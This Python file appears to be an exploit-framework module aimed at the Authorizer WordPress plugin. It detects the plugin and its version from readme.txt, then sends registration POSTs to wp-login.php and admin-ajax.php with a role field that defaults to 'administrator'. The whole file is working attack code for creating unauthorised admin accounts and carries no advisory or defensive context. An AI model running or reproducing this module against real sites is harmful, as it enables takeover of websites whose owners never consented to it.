#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Authorizer WordPress plugin helpers."""

from __future__ import annotations

import re
from typing import Optional, Tuple

from core.framework.base_module import BaseModule
from lib.protocols.http.wordpress import Wordpress


class Wp_authorizer(BaseModule):
    """Open registration with attacker-supplied role."""

    def authorizer_detected(self) -> Tuple[bool, str]:
        readme_path = "/wp-content/plugins/authorizer/readme.txt"
        resp = self.http_request("GET", readme_path, timeout=12, allow_redirects=True)
        if not resp or int(resp.status_code or 0) != 200:
            return False, ""
        text = resp.text or ""
        if Wordpress.wp_looks_like_frontend_shell(resp, readme_path):
            return False, ""
        if not Wordpress.wp_is_valid_plugin_readme(text):
            return False, ""
        if "authorizer" not in text.lower():
            return False, ""
        match = re.search(r"Stable tag:\s*([\w.\-]+)", text, re.I)
        version = match.group(1) if match else ""
        return True, version

    def authorizer_register(
        self,
        username: str,
        password: str,
        role: str = "administrator",
    ) -> Optional[dict]:
        data = {
            "action": "register",
            "user_login": username,
            "user_email": f"{username}@example.com",
            "user_pass": password,
            "role": role,
        }
        for ep in ("/wp-login.php?action=register", "/wp-admin/admin-ajax.php"):
            resp = self.http_request("POST", ep, data=data, timeout=20)
            if not resp:
                continue
            code = int(resp.status_code or 0)
            if code in (200, 302):
                return {"endpoint": ep, "status_code": code, "role": role}
        return None